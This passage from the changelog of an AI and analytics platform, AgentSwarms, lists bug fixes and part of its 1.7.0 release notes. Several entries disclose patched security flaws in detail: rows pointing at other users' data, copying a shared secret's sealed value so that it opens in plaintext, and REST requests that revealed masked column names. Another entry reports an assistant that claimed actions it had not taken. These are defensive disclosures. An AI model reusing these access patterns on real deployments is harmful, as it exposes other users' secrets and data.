  the app is inside the network, and each row says:
  - "Not running" when its name is missing;
  - "Refused the connection" when nothing listens;
  - Degraded, "No answer within 2.5 s", when its name resolves but it is
    slow or stuck;
  - the command that fits each case, set as code. The page used to print a
    hint's commands with their backticks.
    The loopback ports are tried only from outside the network. The
    deployment docs still described a grey "Not running" status that was
    removed when the profiles went; they are corrected.
- **Every page load ran everyone's scheduled work** (R564).
  - **The page-load pass.** The notification bell called `/api/bi/cron` with
    the user's session on every full page load. The route then ran a whole
    pass of every tenant's scheduled work inside that request: 4.5 s on the
    test stack, with nothing due. It ran on whichever replica served the page,
    including web replicas with `DISABLE_INPROCESS_SCHEDULER` set, which the
    AWS, Helm and Kubernetes templates set to keep this work out of the
    request path.
  - **What any signed-in user could do.** Run it in a loop, and read the
    fleet's counts and every failed step's error in the answer.
  - **The fix.** The bell no longer calls the route, which takes only
    `BI_CRON_TOKEN` and each worker's boot token. Each worker has started its
    own scheduler at boot since R95, so nothing depended on the bell's call.
  - **Passes per minute.** The lease stopped passes overlapping, not
    repeating. After one worker restarted, passes began twice a minute, and
    two analytics nodes or a fast database would do the same. A released
    lease now stays closed until 50 s after its pass began, so a pass starts
    at most once a minute fleet-wide. Only the external cron's call may start
    one sooner.
  - **If you call `/api/bi/cron` with a user's session token,** switch to
    `BI_CRON_TOKEN`. User tokens expire within the hour anyway.
- **The approvals inbox read the whole backlog** (R563). The inbox at the
  top of each page read every pending approval the user could see, and the
  server opened each one's sealed text, whenever the app loaded, on every
  change to the approvals table and on every return to the tab: with 252
  waiting that was 0.8 s and 31 KB each time, and it grew with the backlog. Past the database API's
  1,000-row cap the oldest were left out, and the count with them, without
  a word. The inbox now opens the newest 50; its badge and title count every
  one, from the same request; Show older brings the next 50, paged by time
  and id so a page edge skips none and repeats none. Coming back to the tab
  read the list twice (the browser fires both focus and visibilitychange),
  and two reads in flight could land out of order; it is now one read per
  return, one at a time. An older approval that moves up into the first
  page when a newer one is decided is not announced as new.

- **Lakehouse pages waited on an Iceberg catalog that had stopped answering**
  (R562). A registered catalog whose endpoint is down is retried every five
  minutes, and the retry ran inside whichever request next opened a
  lakehouse connection on that worker, so that request waited out the
  endpoint's timeout: 8.7 s per dead catalog. Each worker keeps its own
  retry clock, so with several workers a page usually landed on one that
  was due. The Feature views list took 18.5 s on every open with two dead
  catalogs, and any lakehouse page, query or scheduled read could pay the
  same. The retry now runs in the background on a connection of its own;
  a request still waits for catalogs that are answering, so they are
  attached before its first statement as before, and a query that reads a
  catalog not yet attached waits for that one alone. The list of lakehouse
  tables a user may read (the ML wizard, Data Prep, Feature views) also
  closes its engine connection now; it was the one caller that never did.

- **A row could point at someone else's** (R561). Several tables checked that
  a row was yours but not what it pointed at, and anyone may write their own
  rows straight through the database API. The server, which follows those
  pointers with full access, then reached the other user's row:
  - registering an MCP app overwrote, and removing it deleted, another
    user's MCP server;
  - a model could serve another user's trained version, read its metrics and
    features, and archive it on the next promotion;
  - a version put under another user's model could be served for it;
  - a training job's status returned another user's version;
  - a Slack route could claim a command in another user's workspace: saving
    a route checked its agent but not its workspace;
  - deleting a feature view emptied its stored features before checking it
    was yours.

  The database now refuses such pointers from a user's token (migration
  `20261215000000`), and the server follows each one only to its owner's
  rows. Each needed the other user's id, which someone a model is shared
  with has.

- **Feature views opened with an error toast** (R561). Opening the page
  directly asked for the list before the session was ready, so a refusal
  showed for a moment before the list arrived. It now waits for the session.

- **A secret shared with you could be read through a copy** (R560, S1).
  Sharing a secret lets a colleague use it without seeing it. But the row
  they could read carried its sealed value, and every user could write any
  sealed value into a secret of their own. The server opened a value under
  whichever key it named, so a colleague could save the shared secret's value
  as their own secret and have it resolve, in plaintext, into their own
  pipeline's environment. A shared catalog source's bucket keys and a shared
  knowledge base's connector tokens could be copied the same way; editing
  such a knowledge base source saved the copy as the editor's. Two changes
  close it:
  - A value now opens only in a row of the user whose key sealed it. A copy
    shows "This value was saved by another account and cannot be used here."
    That holds wherever the server opens a stored value: secrets, catalog
    and knowledge base sources, and also warehouse and SaaS connections,
    provider keys, integrations, MCP servers, Git, Slack, Teams, embed keys
    and a sandbox's environment.
  - No browser role can read or write these three columns (migration
    `20261214000000`). Secrets and catalog sources are written by the server,
    for their owner.
  - Key rotation no longer moves a copy onto the key of the row it sits in,
    which would have made it that row owner's own. It is left where it is and
    counted as one the sweep could not move.

  Also, under the service role, a pipeline's destination is crawled and a
  lake schema is mounted only from a source its owner owns; nothing let a
  user point either at someone else's.

- **The assistant's proposals, as tried in the app** (R553 follow-up).
  - A workflow page opened before a pause was approved still held the old
    version, and its next Save quietly switched the schedule back on. Carrying
    out a pause or resume now gives the workflow a new version, so that Save is
    refused as changed elsewhere.
  - Opening the workflow from the approval's message now reads it again.
  - A proposal the tool refused (no schedule, not yours) no longer shows
    "Asked for your approval".
  - After two proposals in one conversation, the default model answered a
    third request with "I have proposed…" without filing anything, and with a
    prompt rule asking for the call every time it still answered "I have
    already proposed…". Answers reach the model as text, so it copied its
    own. Each earlier answer now tells the model what it actually filed (with
    that, it made the call), and an answer that claims a proposal it never
    filed is marked under it.
  - Titles read "Pause the schedule of the workflow “X”" rather than putting a
    possessive after the closing quote.
- **A workflow with a step the database did not know yet failed in the
  database's words** (R542). A run on a database without the migration for a
  Kubeflow, Promote or Deploy step failed with "violates check constraint
  workflow_node_runs_kind_check". It now names the migration the steps need.
  The workflow list also kept "succeeded" for such a run, and now says failed.
- **A gated model could still be promoted without its approver** (R541).
  With approvers named, **Promote** asked them, but a scheduled retrain set to
  promote when better and the registration API's `promote` went straight to
  production, so the gate guarded only the button. Both now raise the request:
  the schedule's last run reads "awaiting approval", the API answers
  `promotion_pending: true`, and production keeps serving until someone who did
  not ask agrees.
- **A failed model job showed a traceback instead of the reason** (R536).
  Training, prediction and import failures raised in the sandbox were stored
  as the full Python traceback, and the Jobs table shows an error's first 200
  characters, which were all call stack. The exception's message now comes
  first, with the traceback kept under it in the log.
- **A registered model with numeric classes answered the wrong class**
  (R533). Scoring read a numeric prediction from a model registered from
  outside as a position in its class list, so a classifier whose classes are
  1, 2 and 3 answered 2 for a predicted 1. Such a model's labels are now its
  own.
- **A warm endpoint scaled to a minimum of 0 never came back** (R532). With
  no copy up, a prediction went the slow way and was not counted, so the
  scaler read no demand and never started a copy however busy the endpoint
  was. A request that finds no copy now counts.
- **A refused request could break the next one on the same connection**
  (R532). The scorer answered a refused or malformed POST without reading
  its body, and on a kept-alive connection that body was read as the next
  request (a 501 for whoever reused it). Such an answer now closes the
  connection.

- **A warehouse query's time included its wait for a free slot** (fixed in
  R531). The time a query spent queued behind others counted as its own,
  against the comment that said it must not.
- **Workbench queries on an object-store source never reached Recent
  queries** (fixed in R531): the source's id did not fit the history's
  connection column, and the insert failed in silence. They are kept, named
  by the bucket. A query the Catalog started and ran was missing too.
- **Twenty-five signed-in pages had no tab title of their own** (fixed in
  R530). They all read "AgentSwarms — Lab", so open tabs could not be told
  apart. Every page now names its tab, a page in the menu as the menu names
  it, and a test keeps it so.
- **Making an agent from a template looked for "already made" by a name or
  tag alone** (fixed in R530, before anything called it again). Knowledge
  bases are readable when they are yours or a sample, so a sample one of the
  same name would have been reused. Each lookup now names you, and takes the
  newest match instead of failing on two.
- **A query's results could look empty under "10 rows"** (fixed in R529). A
  result grid printed every value in full, so a long one (a release's notes,
  a JSON list of 36,751 characters) made each row thousands of pixels tall and
  pushed the short values out of sight. Every result grid (the SQL workbench,
  ETL previews, the BI build and metric previews, data prep, the BI agent's
  tables) now shows each value on one line, lists and objects as JSON rather
  than `[object Object]`, and opens the whole value, indented, with a Copy
  button, from a click on a shortened one.
- **Save and sync on a new scheduled app source synced it twice** (fixed in
  R529). The source was saved as due at once, so the scheduler synced it
  again seconds after the button had. A sync run by hand of every stream a
  source keeps now counts as that interval's run; a sync of only some of
  them leaves the schedule as it was.
- **A toast over an open dialog passed its click to what was beneath it**
  (fixed in R527). With the approvals inbox open, pressing a toast's button
  pressed the inbox card under it instead, and could approve something.
  Toasts now take their own clicks.
- **The approvals inbox called everything a paused agent** (fixed in R521): a
  model promotion and a suggestion about a dataset read "paused", with a
  robot for a face, under "Agents pause here". Each now says what it is
  (paused, asked, suggested), the platform's own items carry an icon, and a
  decided item leaves the list at once instead of at the next refresh.
- **A link followed as the tab went to the background never changed the
  page** (fixed in R520). The browser refuses to animate a page change in a
  hidden document, and the app waited for that animation: the address
  changed and the old page stayed. A page change in a hidden tab now happens
  without the animation.
- **43 icon-only buttons had no name** (fixed in R520): a screen reader read
  them as "button" and there was no tooltip. Each now says what pressing it
  does ("Delete Q3 prompt", "Remove this filter"), and a delete icon is grey
  until pointed at instead of always red.
- **Empty trash said "1 thing and everything that belonged to them"** (fixed
  in R520); one thing is "it".
- **Seven list pages were wider than a phone's screen** (fixed in R518).
  On Agent Builder, Integrations, Knowledge Base, MCP Servers, AI Model
  Catalog, Prompt Library and Skills, one card with a long model id set the
  width of the whole page, which ran off the right edge with its buttons. A
  card grid now fits the screen below its first breakpoint everywhere.
- **The handbook's search showed some headings with their markup** (fixed in
  R518): "A table&amp;apos;s history" instead of "A table's history".
- **A search on Agent Builder that matched nothing said nothing** (fixed in
  R515). It drew an empty grid, which looked like a page still loading. It
  now says no agents match what was typed.
- **Sheets could say that no workbooks match an empty search** (fixed in
  R515). With nothing typed, choosing a list that held no workbooks read
  "No workbooks match" followed by empty quotes. It says no workbooks are
  under these filters, and its button shows them all.
- **On a phone, the menu button said the menu was open when it was closed**
  (fixed in R514). A screen reader heard "Collapse sidebar, expanded" on the
  button that opens the menu. It now says "Open menu" or "Close menu", and
  whether the menu is open.
- **The AI Analyst worked out its findings from 50 rows of a larger result**
  (fixed in R512). In the browser, steps over local datasets ran through the
  workbench's 50-row runner, so a year of 323 days was summed as its first 50
  ("total: 70869.17") and its calendar drew January to March. The check and
  the findings now read the whole result, up to 5,000 rows; a step drawn as a
  chart keeps up to 400 rows, so a calendar covers the year; and a step whose
  visual the question named is no longer reshaped into fewer rows. A step
  re-run by hand reports its query's own row count.
- **Analyst findings printed raw decimals** (fixed in R512): "474150.4844" in
  the findings and "474150.48440000083" in a step's table. They now read
  474,150.48; small values keep four decimals, and years and ids are left as
  they are. The analyst's PDF tables match. A figure in the thousands with
  two decimals, such as a total copied from the facts or one cell of a
  findings table, gains separators too (733,948.02).
- **The analyst's self-check read a trend's slope as its average** (fixed
  after R512's UI test). Told a daily series was "flat at 6.77 per period",
  it flagged daily sales averaging 2,272.28 as suspect data. The facts now
  give the series' mean and call the slope a slope.
- **A governed query filtered to a year returned nothing** (fixed after
  R512's UI test). `order_date = '2023'` was compared with the day labels
  the query grouped by, so the analyst's daily-sales step came back with 0
  rows and no error; on the ungrained date, DuckDB refused to read '2023' as
  a date. A time dimension filtered to a year, quarter or month ("2023",
  "2023-Q2", "2023-07") now means every day in that period.
- **Analyst steps quoted columns in backticks and failed on DuckDB** (fixed
  after R512's UI test). A small model wrote `Order Date` in backticks
  though the prompt says not to, wrote it again when shown DuckDB's error,
  and the self-check's correction did the same, so the question got no
  answer. SQL generated for the local engine is now rewritten to double
  quotes before it runs, the self-check's correction included; warehouse SQL
  is sent as written.
- **The analyst picked the wrong "latest year"** (fixed after R512's second
  UI pass). No prompt said what today was or what dates the data held, so
  over orders running to 2025-12-31 the plan filtered to 2023 and reported
  470,532.51 instead of 733,948.02, and the self-check called 2024 and 2025
  "future years". The plan, the self-check and the findings are now given
  today's date and each date column's earliest and latest value, read with
  one query per local dataset before planning.
- **The self-check corrected a LIMIT that cut nothing** (fixed after R512's
  second UI pass). A governed 4-row step under `LIMIT 101` was rewritten,
  losing its ORDER BY and its governed status, and the yearly chart read
  2024, 2023, 2022, 2025. Such a correction is now refused and the original
  result stands.
- **A corrected step still said it was cut short** (fixed after R512's
  third UI pass). The governed daily step returned the first 100 of 323
  days; the self-check's correction brought back all 323, yet the step's
  note still said "shows only 100 rows" and the findings warned that the
  year's data might be incomplete. A corrected step's note now ends with what
  the corrected query returned, drops a cut the correction cured, and the
  findings are told that the reason for a correction describes the first
  run.
- **A visual the question asked for went to the wrong step, or nowhere**
  (fixed after R512's second UI pass). Visuals were matched to steps by
  position: the calendar went to the total and the treemap was never drawn,
  and the findings said no pivot was provided while one was drawn. Visuals
  are now matched by what they show, each gets its own step, and the
  findings name any visual no step was drawn as.
- **A Percent format printed a ratio as "0.14%"** (fixed in R512). A chart,
  table, KPI or PDF now reads the scale from its values, so a margin of 0.14
  prints 14%, and an Excel export gives the column Excel's own percent. The
  value-format picker can state the scale (0.14 → 14%, or 14 → 14%). The
  builder's suggested narratives and its raw-rows preview read the scale
  the same way.
- **A top or bottom narrative added up a running total** (fixed in R512), so
  the Grand Prix points race ranked drivers by twenty rounds of running points
  summed. A running total is now ranked by each item's latest value and an
  average or rate by its average, read from the column's name; the new
  **The measure is** option says which when the name does not.
- **A dashboard's scheduled refresh skipped every page after the first**
  (R510). It read the copy of page 1 that a dashboard keeps for older
  versions, so widgets on later pages were never refreshed and their alerts
  never ran. Catalog lineage, the check shown before deleting a dataset or a
  semantic model, and a metric's usage read the same copy, so something used
  only on page 2 looked unused. All of them now read every page.
- **Visuals asked for by name in one message came back as bar charts**
  (R511). Asking chat for "sales by industry as a treemap, sales by product as
  a pareto chart" split the request into one question per visual, and the
  split dropped the visual each named; the AI Analyst's steps did the same.
  Each part now keeps its visual. A bar chart whose category and measure were
  the wrong way round is swapped back, and a single figure is captioned by its
  measure ("Total sales") rather than the planner's instruction. A gauge of
  a ratio against a percentage target (a 0.12 margin against 15) reads 12%
  against 15%, where it read "target 15 · 1%". The answer's own "12%" for
  that margin is no longer marked "Not checked against the data".
- **A narrow table in a PDF printed numbers cut short** (R510, fixed in
  R511). A cell too narrow for its text lost characters from the end, so a
  lap heatmap printed "1." for 1.5 and "-1.0" for -1.09. Numbers are now set
  smaller to fit, one size for the whole table, with less padding first, and
  are never cut; a name that does not fit ends in "…".
- **The schedule dialog closed a schedule being written when the session
  refreshed** (R509, fixed in R510). Its list reloaded on every new sign-in
  token, about hourly, and the reload shut the form. A delete, on/off switch
  or send that failed outright also said nothing; each now says what failed.
- **A report table with no rows drew a header in the preview but a line in
  the PDF** (R508), so the two could break pages differently. Both now print
  `[no rows: …]` at the same height. A parameter that matches nothing makes
  this common.
- **AI charts drew empty frames for a column the query never returned**
  (R507). The AI Analyst's step charts, Visual BI in chat and embeds drew
  whatever columns the model named; only generated dashboards were checked.
  All of them now are, and so is a field the chart left out entirely.
- **An embedded agent's chart was chosen before its query ran** (R507), from
  six types. It is now chosen from the rows that came back, by the same step
  the app uses.
- **BI: found generating dashboards, asking the analyst and chatting in the
  browser** (R507).
  - A combo's date axis read raw timestamps, and a monthly axis read in weeks.
  - A generated calendar and small multiples showed the first 500 rows of
    orders, not the totals: a generated widget that hits the snapshot cap is
    now aggregated in SQL at once.
  - A refresh dropped a combo's extra measures and a treemap's colour.
  - The analyst pivoted a year of days into columns, which can only be shown
    as a table.
  - Governed time axes came back unordered, also on refresh.
  - An embed charted a table it was not asked about.
  - A calendar's first two month names could print on top of each other.

- **A map of US state codes drew countries** (R506). Postal codes are also
  country codes, so a map of claims by state shaded Azerbaijan, Colombia,
  Gabon and Israel and left Florida, New York, Ohio, Texas and Washington
  unmatched. A map now draws states when its values are states.
- **A pivot no longer adds up averages** (R506). Its totals summed every
  column, so a pivot of average ride length totalled the averages. Averages,
  rates, percentages and distinct counts now get no total, and lowest and
  highest values total as the lowest and highest.

- **Category labels printed over each other in a narrow card** (R505). A
  column or combo chart decided whether its labels fit flat as if every card
  were 640 pixels wide, so five area names in a third-width card overlapped.
  It now measures its own width, less a legend at its side, and angles the
  labels when they do not fit.
- **A treemap's tooltip did not name the tile** (R505). It read `: 452.0k`;
  it now gives the name, and the colour measure when there is one.
- **A missing colour column no longer turns a chart into a table** (R505).
  When a query stopped returning the column a line, rank chart, radial bars or
  treemap took its colours from, the chart was shown as a table or the colours
  were read from another text column. The colour column is now dropped and the
  palette colours the chart, as when none was set.
- **A live line chart came back with its days shuffled** (R503). A
  Direct-query widget, or one that adds up in SQL, runs as
  `SELECT … FROM (<its SQL>)` with the filters around it, and the wrapper
  dropped the query's own `ORDER BY`. Grouped rows came back in any order, so
  a station's daily rides drew a scribble and a moving average over them was
  noise. The wrapper now repeats the order when it names returned columns or
  positions (`ORDER BY 1`, `ORDER BY rides DESC`).
- **A live widget showed the last answer while it fetched the next** (R503).
  On a page opened by a click, the chart drew every station's rows, or the
  station clicked before, under a title naming the new one for as long as the
  query ran. It now dims and says "Updating…", and before its first answer it
  shows its snapshot narrowed to the click, as an Import widget does.
- **Sliders had no name for screen readers** (R503). The label was put on the
  slider's frame, not on the handle that has the slider role, and the zoom
  bar's handles were read out as "Min value: undefined". Both now say what
  they set. The button that clears a click's filter was a 10-pixel target named
  only by a tooltip; it is larger and says which filter it clears.
- **A link to a place on the page opened a new tab** (R503). Every link in a
  text widget or a chat answer opened in a new tab, `#…` links included; those
  now stay in the tab.
- **A title with `{{…}}` showed as written outside its widget** (R503). The
  widget menu's label, error messages, exported file names, the alert's widget
  list, Explore and a report's copy of the widget now show the title filled in.
- **A live widget on a dashboard's second page was "not found"** (R501). The
  direct-query route looked for widgets only in the first page's list, so a
  Direct-query widget on any other page fell back to its stored snapshot.
- **Editing a widget reset its appearance** (R500). The editor rebuilt the
  widget from the fields it shows, so saving an edit dropped the accent, card
  style and title settings, and turned a Direct widget back to Import. An
  image widget lost its appearance the same way. Both are now carried over.
- **Suggested narratives summed ranks** (R500). The first numeric column was
  taken as the measure, so a standings table offered "the top 3 given names by
  position" with percentages of summed positions, and a picture column could
  name the rows. Ranks, rounds, sequence numbers and ids are no longer
  measures. Pictures, links and colours are no longer labels. The visual's own
  measure and category come first.
- **A quote in a governed filter matched the wrong rows on Databricks** (R499).
  The semantic layer escaped a quote by doubling it on every engine. Spark
  reads `'O''Brien'` as two literals and joins them, so a filter on O'Brien
  silently matched "OBrien"; BigQuery rejected the query. Both now get `\'`,
  the escape their SQL references document, in filters, `contains` patterns
  and string parameters. The new field builder uses the same escaping.
- **A grantee could read their grant's column mask** (R492), the one R491 left
  open. A mask is a list of column names, and the policy on
  `iam_resource_grants` served grantees their grant rows whole, so
  `GET /rest/v1/iam_resource_grants?select=column_mask` named the columns it
  hides, for datasets, dashboards, semantic models and ontologies alike, and a
  filter on the column answered for any name one guessed. Migration
  `20261116000000` serves a grant to its grantee directly only when it masks
  nothing; superadmins (the IAM console) and the server still read every grant,
  and `my_resource_grants()` gives the grantee each grant's row filter and
  whether it masks, never which columns. The dashboard page's row filters now
  come from it, so a masked grant's filter is not lost. The server's readers
  that applied a dataset's mask with the user's session (an agent's
  `sql_query` and its description, doc-gen, the semantic source picker) read
  the grants with the service role, scoped to the viewer, instead of finding
  none on the new schema and listing a masked share without columns. And a
  restricted dashboard viewer was sent the whole mask, to mask the rows stored
  in the dashboard's document; now only the terms that document names, which
  they read anyway. Both migration harnesses check it as a real grantee and a
  real superadmin over PostgREST.
- **A grantee could read a share's masked column names, and sometimes their
  values** (R491). The database served a shared dataset's own row to every
  grantee, and its column list is the owner's, so
  `GET /rest/v1/user_data_tables?select=columns` named every column a grant
  masks, and the browser SQL engine passed that list into the SQL page's and
  BI's prompts for a share whose row filter admits no rows. Migration
  `20261115000000` serves a share with a mask only through `shared_datasets()`
  and `shared_dataset_columns()`, which leave the masked columns out; a share
  with nothing masked reads as before. `shared_dataset_rows()` compared a mask
  with the column names case-sensitively and untrimmed, so a mask typed
  `Salary` over a column `salary` sent the salaries to the grantee's browser;
  it now matches as the app does, ignoring case and surrounding spaces. Both
  migration harnesses now check this as a real grantee over PostgREST. Still
  open: the grant row itself (`iam_resource_grants.column_mask`) is readable
  by its grantee, so the mask's terms still reach them (R492 closes it).
- **The typecheck ran out of memory on Node 20** (R490). The project's types
  outgrew Node 20's default heap of about 2 GB, and CI's Node 20.19 leg failed
  at R489 while Node 22 passed. `npm run typecheck` and CI now give `tsc` 4 GB,
  as `npm run build` already gets 6.
- **A share's masked column names reached the model** (R489). The agent
  `sql_query` tool's description, the document generator's planning context and
  the semantic model's source picker (and its "generate with AI" prompt) listed a
  shared dataset's columns as the owner has them, so the names of columns the
  share masks were in the prompt, though never their values. All three now list
  only the columns the viewer's grants allow, through the same mask the row path
  applies, and a share whose grant cannot be read lists no columns rather than
  all of them. The database's half, the REST API and the browser SQL engine's
  fallback, is R491's.
- **Sandboxes and Spark on Kubernetes from `deploy/k8s` could not run**
  (R488). The app ran as the namespace's `default` account with no token, while
  the sandbox and Spark bindings named two accounts nothing ran as; an unset
  `NOTEBOOK_K8S_NAMESPACE` put sandboxes in the app's own namespace, where the
  app had no rights; sandboxes were told a Docker name to call the app back on;
  and the Spark NetworkPolicy refused the app's check on each driver. All fixed,
  with a check-infra rule and tests that fail on the old manifests. The admin
  preflight now resolves the sandbox namespace and the Docker network exactly
  as the orchestrator does, where it had checked defaults of its own. The Spark
  executor pod template can come from a ConfigMap
  (`SPARK_K8S_EXECUTOR_POD_TEMPLATE_CONFIGMAP`), which the driver pod mounts;
  before, the documented way could not work. `SPARK_K8S_PULL_POLICY` reaches the
  executors too.
- **One large dataset failed every local query** (R487). A scheduled
  refresh, a data alert, a semantic query or an agent's `sql_query` loaded every
  dataset the user could read, and one of them over its row cap
  (`BI_LOCAL_ROWS_PER_TABLE_CAP`, `SQL_TOOL_MAX_ROWS`) failed them all: a dataset
  shared with them over 20,000 rows was enough. Only the datasets a query names
  are loaded now, so an oversized one is refused by the queries that read it and
  no others, still never answered from its first rows. `list_data_tables` lists
  it with a note instead of failing.
- **Settings that misread an empty value or the port** (R486). An empty
  `HTTPS_PROXY`, `HTTP_PROXY` or `NO_PROXY`, as `.env.example` ships them, hid
  `ALL_PROXY` and the lower-case names; an empty `DATASET_VERSION_ROW_CAP` turned
  off row snapshots for every dataset; the self-call fallback ignored `PORT`; and
  a workflow's Swarm step ignored `PUBLIC_APP_URL` and `SITE_URL`.
- **The AWS Terraform could not be applied** (R484). The emulator's first run
  found two bugs that would have stopped the first apply on a real account:
  `modules/sandboxes` decided a `count` from an id the network module had not
  made yet, which cannot be planned; and four security group descriptions had an
  apostrophe, which EC2 refuses. Each has a test.
- **Wrong statements in the docs** (R485), found while writing the missing
  settings: self-calls fall back to port 8080, not `$PORT`; `NOTEBOOK_DOCKER_HOST`
  is an http URL (default `http://notebook-docker-proxy:2375`), not a unix socket;
  an unset `NOTEBOOK_K8S_NAMESPACE` means the app pod's own namespace first;
  the Spark image is 4.1.4, not 4.2.0; the egress allow-list path is in the app's
  container, not the proxy's; the Spark sizes apply only under `SPARK_PROVIDER=k8s`,
  and the Spark node selector, tolerations, pull policy and uid reach the driver
  pod only; the in-app Upgrades entry said a rollback needs the backup, where a
  release rolls back by its version.
- **Local image builds sent data they never use** (R484, R485). `.dockerignore`
  now leaves out agent worktrees (`.claude`, whole copies of the repository:
  with twenty-three of them a build took hours to start on a slow disk), nested
  `node_modules`, `backups`, `supabase-docker`, Terraform's files and
  `connectors.json`.
- **A release whose changelog is long still publishes its page** (R483). 1.7.0's
  images were built, tested, signed and pushed, then its GitHub release was refused:
  the notes ran past GitHub's 125,000 characters. Notes that would not fit now carry
  the summary, the Upgrading entries, every image's digest and the migrations, and
  link to the CHANGELOG at the tag for the rest. 1.7.0's page was published that way
  from the same run's artifacts.

## 1.7.0 — 2026-11-14

AgentSwarms 1.7.0 is the first release published as images, and the first that deploys
to AWS without assembling it by hand. Every image is built for amd64 and arm64,
smoke-tested, scanned and signed. An install picks a release with `AGENTSWARMS_VERSION`,
and rolls back the same way. The schema now installs on a plain PostgreSQL such as
Amazon RDS. `deploy/aws` deploys the whole platform with Terraform: as VMs behind a load
balancer, on Amazon ECS, or on EKS from the new Helm chart. Users' code runs on Fargate
there, or on a node pool of its own. Behind a load balancer, restarts and rolling
deploys no longer cut replies off, and the scheduler runs once across the fleet. The
lakehouse gains Iceberg v3, time travel and Iceberg targets on the Spark engine, and the
catalog reads Hive Metastore and AWS Glue. On security: credentials, traces and
approvals are sealed under per-user and customer keys, sandboxes are isolated from one
another, and a dynamic scan of the running app found nothing exploitable. Read Upgrading
before you move: several migrations must be applied in the order given there.

### Changed

- **The app image carries no install's settings, and only what the server runs
  (R469).** The Dockerfile takes no `VITE_*` build argument any more, and Compose
  passes none. The browser's settings reach the page at runtime (R464), and Compose
  hands the whole `.env` to the app, so an install that only ever set `VITE_*` keeps
  every setting. A change now takes a restart, not a rebuild. The image is built in
  two stages: the runtime keeps the built bundle, the server's own modules and the
  production dependencies, and no source tree, no dev dependencies and no npm: 2.36 GB,
  from 3.16 GB. The build proves that pruning the dev dependencies removed nothing the
  server imports (`scripts/check-runtime-imports.mjs`).
- **The Office renderer runs as its own user (R469).** Every render, LibreOffice
  included, ran as root on documents built from user content.

- **`pg_net`, `pgmq`, `supabase_vault` and `pg_cron` are optional (R467).** Only
  `vector` is required. The email queue that used the first three was removed by
  migration 20260716000000. A database without them skips each with a notice instead
  of failing a migration, and Supabase databases install exactly as before.
- **Load balancers should check `/api/health/ready?scope=local` (R463).** It answers 503
  while an instance drains or on an analytics node, and it leaves the database out, so a
  database failover no longer marks every instance unhealthy at once (on ECS, that would
  replace them all). `/api/health/ready` keeps its database check for alarms.
- **The scheduler lease is two minutes, renewed while a pass runs, and fails closed
  (R463).** It was ten minutes and never renewed, so a holder that died mid-pass stopped
  scheduled work fleet-wide for up to ten minutes. An error claiming it used to count as
  holding it, so every replica ran the pass whenever the database stumbled. Now that minute
  is skipped. A pass that loses the lease or receives SIGTERM starts no further steps and
  lists the ones it left. `SCHEDULER_LEASE_TTL_MS` sets the length.
- **One version set where everything works with everything (R459).** Spark moves from
  4.2.0 to **4.1.4**, the newest Spark every connector is built for: Delta 4.4.1, Iceberg
  1.12.0 (Iceberg publishes no runtime for Spark 4.2), `hadoop-aws` 3.4.2 to match the
  image's Hadoop, and the sandbox image's `pyspark-client` 4.1.4. DuckDB is **1.5.5** in
  all three places it runs: the server (`@duckdb/node-api` 1.5.5-r.2), the browser
  (`@duckdb/duckdb-wasm` 1.33.1-dev64.0, its 1.5.5 build; the npm `latest` tag still
  points at a 1.5.4 build) and the sandbox image (`duckdb==1.5.5`). Before, the three
  ran 1.5.5, 1.5.4 and whatever a rebuild picked (1.5.6). Not 1.5.6: the ORC reader is a
  community extension published for 1.5.5 and not for 1.5.6. DuckDB 2.0 waits for a
  stable duckdb-wasm 2.0. See
  [ETL pipelines](docs/ETL_PIPELINES.md) and
  [the assessment](docs/LAKEHOUSE_ASSESSMENT.md).
- **The Spark servers no longer run the Spark UI.** A Spark Connect job's call site is its
  request, which carries a read's S3 options, so the UI listed every run's keys.

### Added

- **Behind CloudFront, a long chat turn no longer ends in a 504 (R481).** CloudFront
  gives up on an answer whose first byte takes over 60 s, and an agent's tool rounds
  often take longer. With `EARLY_HEADERS_AFTER_MS` set (deploy/aws sets 45000 when it
  puts CloudFront in front), a turn not answered by then sends its headers at once,
  keeps the line alive, and streams the answer when it comes; a failure arrives in the
  stream with the status it would have had, and the playground, the canvas and every
  other reader of `/api/chat` show it as the error it is. Unset, nothing changes.
- **Deploy to AWS with Terraform: VMs behind a load balancer, Amazon ECS, or EKS (R480).**
  `deploy/aws/terraform/{vm,ecs,eks}`, then `terraform apply -var release=1.7.0 -var
admin_email=you@example.com`. Each root builds the same base:
  - a VM across 2 or 3 AZs;
  - RDS PostgreSQL 17 (Multi-AZ above the `dev` size);
  - versioned, encrypted S3 buckets for the lake and Supabase Storage;
  - every secret, generated inside AWS by a Lambda (Terraform's state never holds
    one);
  - one load balancer, with HTTPS from your domain's certificate or CloudFront's own
    name.

  The app runs as Docker containers on each VM, as ECS services on EC2, or from the
  new Helm chart `deploy/helm/agentswarms` on EKS. Users' code runs in Fargate tasks
  or on a tainted node pool, in subnets with no route out. A one-off deploy task (a
  Helm hook on EKS) migrates the database and creates the first admin before anything
  starts. Upgrading is changing `release`. Sizes `dev`, `small`, `medium` and `large`
  live in `deploy/aws/spec/sizes.json`; `dev` costs about $260 to $400 a month before
  usage. See [AgentSwarms on AWS](docs/deploy/AWS.md).

- **A deploy makes its own first admin, and two deploys never migrate at once (R479).**
  The db-migrate image gains `deploy` (migrate, then create the admin) and
  `create-admin`, which creates `ADMIN_EMAIL` through GoTrue with the address already
  confirmed and leaves an existing admin as it is. A deploy cannot leave the first
  admin to a sign-up: that address is a permanent superadmin, and until someone
  registers it, whoever does first gets it. `apply-migrations.sh` now takes a database
  lock, so two deploy tasks starting together run each migration once. With
  `LAKEHOUSE_CATALOG_PASSWORD` set, `bootstrap` also makes the lakehouse catalog's role
  and database on the same server, and the app fills that password into a
  `LAKEHOUSE_CATALOG_URL` that has none. On Kubernetes, `NOTEBOOK_K8S_NODE_SELECTOR`
  and `NOTEBOOK_K8S_TOLERATIONS` put every sandbox on a node pool of its own. Unset,
  nothing changes.
- **An egress proxy that fetches its allow-list, for ECS and EKS (R478).** A new
  image, `ghcr.io/agentswarms-fyi/egress-proxy`, is squid plus a loop that pulls the
  sandbox allow-list from the app every 30 s, where the app cannot write the proxy's
  files or restart it. With `NOTEBOOK_EGRESS_MODE=pull` and `NOTEBOOK_EGRESS_PULL_TOKEN`
  set, a save in Admin → Developer runtime says the proxy picks it up within a minute.
  The proxy starts by refusing everything until its first list arrives, and keeps its
  list when a pull fails. It also refuses private addresses unless they are listed by
  IP, because in a VPC those ranges are the database and the app. Compose is
  unchanged: its proxy still gets the list written for it, and still allows a LAN
  object store.
- **Sandboxes on Amazon ECS: one Fargate task each (R477).** On AWS, set
  `NOTEBOOK_RUNTIME_BACKEND=ecs` (or pick Amazon ECS in Admin → Developer runtime),
